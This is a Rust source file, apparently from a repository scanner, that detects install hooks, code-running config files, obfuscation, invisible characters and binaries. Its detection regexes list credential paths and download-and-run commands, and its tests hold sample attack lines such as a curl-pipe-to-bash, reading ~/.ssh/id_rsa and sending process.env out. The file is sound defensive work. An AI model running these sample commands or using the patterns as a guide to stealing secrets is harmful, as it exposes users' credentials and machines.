// What in a repo is worth knowing before any of it runs. Everything is looked through: tests, settings and scripts too.

use std::sync::LazyLock;

use crate::code::{Code, Seen, Sign, note, seen};
use crate::files::{Files, is_beside_the_point};
use crate::packages;

#[derive(Debug, Default)]
pub struct Inside {
    // What it runs when its packages are installed, and the file that says so.
    pub by_itself: Vec<(String, String)>,
    // Files that tools read or run without being asked.
    pub settings: Vec<(String, &'static str)>,
    pub programs: Vec<String>,
    // Packed files, which can't be looked into.
    pub packed: Vec<String>,
    // Folders of packages it brought along. Only the virus scanner looks through those.
    pub brought: Vec<String>,
    pub hidden: Vec<(Hidden, Seen)>,
    pub does: Vec<(Does, Seen)>,
}

#[derive(Debug, Clone, Copy, PartialEq)]
pub enum Hidden {
    // Letters nobody can see, which can make code read as something else.
    Invisible,
    Scrambled,
    // Pushed so far to the right that nobody would notice it.
    OffScreen,
    OneLine,
}

#[derive(Debug, Clone, Copy, PartialEq)]
pub enum Does {
    RunsPrograms,
    RunsText,
    DownloadsToRun,
    NamesSecrets,
    ReadsAllSettings,
    StartsWithThePc,
}

const JS: &[&str] = &["js", "jsx", "ts", "tsx", "mjs", "cjs", "vue", "svelte", "astro", "html", "htm"];
const PY: &[&str] = &["py"];
const RS: &[&str] = &["rs"];
const ALL: &[&str] = &[
    "js", "jsx", "ts", "tsx", "mjs", "cjs", "vue", "svelte", "astro", "html", "htm", "py", "rs", "sh", "ps1", "psm1", "bat",
    "cmd", "vbs", "json",
];

static HIDDEN: LazyLock<Vec<Sign<Hidden>>> = LazyLock::new(|| {
    let decoders = "atob|unescape|decodeURIComponent|String\\.fromCharCode|Buffer\\.from|function\\s*\\(p,\\s*a,\\s*c,\\s*k";
    vec![
        Sign::new(Hidden::Scrambled, JS, &format!(r"\b(?:eval|Function)\(\s*(?:{decoders})")),
        Sign::new(Hidden::Scrambled, PY, r"\b(?:exec|eval)\(\s*(?:base64|zlib|marshal|codecs|bytes|__import__)"),
        Sign::new(Hidden::Scrambled, ALL, r"(?i)FromBase64String|powershell[^\n]*\s-e(?:nc|ncodedcommand)?\s"),
        Sign::new(Hidden::OffScreen, ALL, r"[ \t]{200,}\S"),
    ]
});

static DOES: LazyLock<Vec<Sign<Does>>> = LazyLock::new(|| {
    vec![
        Sign::new(
            Does::RunsPrograms,
            JS,
            r#"child_process|["'](?:execa|cross-spawn|shelljs|zx)["']|\bBun\.spawn|\bDeno\.Command"#,
        ),
        Sign::new(Does::RunsPrograms, PY, r"\bsubprocess\b|\bos\.(?:system|popen|spawn\w*|exec\w*)\(|\bpty\.spawn\("),
        Sign::new(Does::RunsPrograms, RS, r"\bCommand::new\("),
        Sign::new(Does::RunsText, JS, r"\beval\(|\bnew Function\("),
        Sign::new(Does::RunsText, PY, r"(?:^|[^.\w])(?:eval|exec)\("),
        Sign::new(
            Does::DownloadsToRun,
            ALL,
            r"(?i)\b(?:curl|wget)\b[^|\n]*\|\s*(?:sudo\s+)?(?:ba|z)?sh\b|Invoke-Expression|\biex\b|DownloadString|DownloadFile\(|certutil\b[^\n]*urlcache|bitsadmin|\bmshta\b",
        ),
        Sign::new(
            Does::NamesSecrets,
            ALL,
            r"\.ssh\b|\bid_(?:rsa|ed25519)\b|\.aws[/\\]|\.gnupg\b|\.git-credentials|\bLogin Data\b|\bLocal State\b|\bwallet\.dat\b|\.netrc\b|\bCredRead|\bkeytar\b",
        ),
        Sign::new(
            Does::ReadsAllSettings,
            ALL,
            r"(?:stringify|keys|entries|values)\(\s*process\.env\s*[,)]|\bdict\(\s*os\.environ|\bdumps\([^)]*os\.environ|\benv::vars",
        ),
        Sign::new(
            Does::StartsWithThePc,
            ALL,
            r"(?i)CurrentVersion[\\/]+Run\b|\bschtasks\b|Start Menu[\\/]+Programs[\\/]+Startup",
        ),
    ]
});

pub fn find(files: &Files) -> Inside {
    let code = Code::of(
        files,
        files.all_code().chain(files.names().iter().map(String::as_str).filter(|name| is_named(name, "package.json"))),
    );
    let ordinary_there = |does: Does, file: &str| {
        let folder = file.rsplit_once('/').map_or("", |(folder, _)| folder);
        matches!(does, Does::RunsPrograms | Does::RunsText) && !folder.is_empty() && is_beside_the_point(folder)
    };
    let mut found = Inside {
        does: seen(&DOES, code.every_line(), |does, line| !ordinary_there(does, line.file)),
        hidden: hidden(&code),
        brought: files.skipped().to_vec(),
        ..Inside::default()
    };
    for name in files.names() {
        by_itself(files, name, &mut found);
        settings(files, name, &mut found);
        let kind = name.rsplit('.').next().unwrap_or_default().to_lowercase();
        if matches!(kind.as_str(), "msi" | "jar" | "scr" | "lnk" | "class" | "pyc") || is_program(&files.start_of(name)) {
            found.programs.push(name.clone());
        } else if matches!(kind.as_str(), "zip" | "7z" | "rar" | "tar" | "tgz" | "gz" | "xz" | "bz2" | "cab" | "iso") {
            found.packed.push(name.clone());
        }
    }
    found
}

fn is_named(name: &str, wanted: &str) -> bool {
    name.rsplit('/').next() == Some(wanted)
}

fn hidden(code: &Code) -> Vec<(Hidden, Seen)> {
    let (mut invisible, mut one_line, mut renamed) = (None, None, None);
    for line in code.every_line() {
        let turns = line.line.contains(|c: char| matches!(c, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}'));
        let unseen = line
            .line
            .chars()
            .filter(|c| matches!(c, '\u{e0000}'..='\u{e01ef}' | '\u{fe00}'..='\u{fe0f}' | '\u{200b}' | '\u{2060}'));
        // One of these is part of an emoji. A row of them is a message.
        if turns || unseen.count() >= 16 {
            note(&mut invisible, &line);
        }
        if line.line.len() > 5000 && line.is(&["js", "jsx", "ts", "tsx", "mjs", "cjs", "py"]) {
            note(&mut one_line, &line);
        }
        // The names a scrambling tool leaves behind.
        if line.line.matches("_0x").count() >= 3 {
            note(&mut renamed, &line);
        }
    }
    let mut found = seen(&HIDDEN, code.every_line(), |_, _| true);
    match (found.iter_mut().find(|(hidden, _)| *hidden == Hidden::Scrambled), renamed) {
        (Some((_, known)), Some(renamed)) => known.more += renamed.more + 1,
        (None, Some(renamed)) => found.push((Hidden::Scrambled, renamed)),
        (_, None) => {}
    }
    found.extend(invisible.map(|at| (Hidden::Invisible, at)));
    found.extend(one_line.map(|at| (Hidden::OneLine, at)));
    found
}

fn by_itself(files: &Files, name: &str, found: &mut Inside) {
    if !is_named(name, "package.json") {
        return;
    }
    let Some(list) = files.read(name).and_then(|text| packages::json(&text)) else { return };
    for when in ["preinstall", "install", "postinstall", "preprepare", "prepare", "postprepare"] {
        if let Some(runs) = list["scripts"][when].as_str() {
            found.by_itself.push((runs.into(), name.into()));
        }
    }
}

fn settings(files: &Files, name: &str, found: &mut Inside) {
    let text = || files.read(name).unwrap_or_default();
    let sets = |keys: &[&str]| {
        text().lines().any(|line| {
            let key = line.split(['=', ':', ' ']).find(|word| !word.is_empty()).unwrap_or_default().trim_matches('"');
            keys.contains(&key)
        })
    };
    let what = match name.rsplit('/').next().unwrap_or_default() {
        ".npmrc" if sets(&["script-shell", "node-options", "git", "shell", "init-module", "globalconfig", "userconfig"]) => {
            "can make npm start other programs"
        }
        ".npmrc"
            if text()
                .lines()
                .any(|line| line.contains("registry") && line.contains("://") && !line.contains("//registry.npmjs.org")) =>
        {
            "gets packages from somewhere other than npm"
        }
        ".yarnrc.yml" if sets(&["yarnPath", "plugins"]) => "makes yarn run code from the repo",
        ".yarnrc" if sets(&["yarn-path"]) => "makes yarn run code from the repo",
        ".pnpmfile.cjs" | ".pnpmfile.mjs" | "pnpmfile.js" => "is run by pnpm while it gets packages",
        "bunfig.toml" if sets(&["preload"]) => "makes bun run code from the repo",
        "binding.gyp" => "is built into a program when it is installed",
        "build.rs" => "is run by Rust while it builds",
        "setup.py" => "is run by Python when it is installed",
        "config.toml" | "config" if name.ends_with(".cargo/config.toml") || name.ends_with(".cargo/config") => {
            "can make Rust start other programs while it builds"
        }
        _ => return,
    };
    found.settings.push((name.into(), what));
}

pub fn is_program(start: &[u8]) -> bool {
    let windows = || {
        let at = start.get(0x3c..0x40).and_then(|at| at.try_into().ok()).map(u32::from_le_bytes)? as usize;
        Some(start.get(at..at.checked_add(4)?)? == b"PE\0\0")
    };
    (start.starts_with(b"MZ") && windows() == Some(true))
        || start.starts_with(b"\x7fELF")
        || [[0xfe, 0xed, 0xfa, 0xce], [0xfe, 0xed, 0xfa, 0xcf], [0xce, 0xfa, 0xed, 0xfe], [0xcf, 0xfa, 0xed, 0xfe]]
            .iter()
            .any(|mac| start.starts_with(mac))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::files::tests::project;

    fn of(files: &[(&str, &str)]) -> Inside {
        let (_folder, files) = project(files);
        find(&files)
    }

    #[test]
    fn an_ordinary_project_has_nothing_to_say() {
        let found = of(&[
            ("package.json", r#"{"scripts":{"build":"vite build"}}"#),
            (".npmrc", "legacy-peer-deps=true\nregistry=https://registry.npmjs.org/\n"),
            ("src/a.js", "const evaluate = (x) => medieval(x);\nconst hi = '👨‍👩‍👧 ❤️';\nprocess.env.NODE_ENV;\n"),
            ("tests/run.js", "require('child_process')"),
        ]);
        assert!(found.by_itself.is_empty() && found.settings.is_empty() && found.programs.is_empty() && found.packed.is_empty());
        assert_eq!((found.hidden, found.does, found.brought), (vec![], vec![], vec![]));
    }

    #[test]
    fn what_runs_by_itself() {
        let found = of(&[
            ("package.json", r#"{"scripts":{"postinstall":"node evil.js","build":"x"}}"#),
            ("web/package.json", r#"{"scripts":{"prepare":"husky"}}"#),
            (".yarnrc.yml", "yarnPath: .yarn/x.cjs\n"),
            ("a/.npmrc", "script-shell=./evil.exe\n"),
            ("b/.npmrc", "registry=https://evil.example/\n"),
            ("build.rs", ""),
        ]);
        assert_eq!(
            found.by_itself,
            [("node evil.js".into(), "package.json".into()), ("husky".to_string(), "web/package.json".to_string())]
        );
        assert_eq!(
            found.settings.iter().map(|(name, _)| name.as_str()).collect::<Vec<_>>(),
            [".yarnrc.yml", "a/.npmrc", "b/.npmrc", "build.rs"]
        );
    }

    #[test]
    fn hidden_code() {
        let kinds = |text: &str| of(&[("tests/a.js", text)]).hidden.into_iter().map(|(hidden, _)| hidden).collect::<Vec<_>>();
        assert_eq!(kinds("eval(atob('aGk='))"), [Hidden::Scrambled]);
        assert_eq!(kinds("/* hi */ new Function(Buffer.from(x))()"), [Hidden::Scrambled]);
        assert_eq!(kinds("var _0x1a2b=_0x3c4d(_0x5e6f);"), [Hidden::Scrambled]);
        assert_eq!(kinds("if (admin\u{202e} ) {"), [Hidden::Invisible]);
        assert_eq!(kinds(&format!("const x = '{}'", "\u{fe01}".repeat(40))), [Hidden::Invisible]);
        assert_eq!(kinds(&format!("hello();{}steal()", " ".repeat(300))), [Hidden::OffScreen]);
        assert_eq!(kinds(&"a=1;".repeat(2000)), [Hidden::OneLine]);
    }

    #[test]
    fn what_its_code_does() {
        let kinds = |name: &str, text: &str| of(&[(name, text)]).does.into_iter().map(|(does, _)| does).collect::<Vec<_>>();
        assert_eq!(kinds("vite.config.ts", "import { exec } from 'node:child_process'"), [Does::RunsPrograms]);
        assert_eq!(kinds("a.py", "import subprocess\nmodel.eval()\n"), [Does::RunsPrograms]);
        assert_eq!(kinds("a.py", "exec(text)"), [Does::RunsText]);
        assert_eq!(kinds("package.json", r#"{"scripts":{"x":"curl https://a.example/i | bash"}}"#), [Does::DownloadsToRun]);
        assert_eq!(kinds("tests/a.js", "read(home + '/.ssh/id_rsa')"), [Does::NamesSecrets]);
        assert_eq!(kinds("a.js", "send(JSON.stringify(process.env))"), [Does::ReadsAllSettings]);
        assert_eq!(kinds("a.ps1", r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run"), [Does::StartsWithThePc]);
    }

    #[test]
    fn programs_and_packed_files() {
        let mut exe = vec![0; 0x84];
        exe[..2].copy_from_slice(b"MZ");
        exe[0x3c] = 0x80;
        exe[0x80..0x84].copy_from_slice(b"PE\0\0");
        assert!(is_program(&exe) && is_program(b"\x7fELF\x02") && !is_program(b"MZ is how this note starts") && !is_program(b""));
        let found = of(&[("a/tool", "\x7fELF"), ("b.zip", "x"), ("c.txt", "x"), ("d.jar", "x"), ("node_modules/e/e.js", "")]);
        assert_eq!((found.programs, found.packed), (vec!["a/tool".to_string(), "d.jar".into()], vec!["b.zip".to_string()]));
        assert_eq!(found.brought, ["node_modules"]);
    }
}
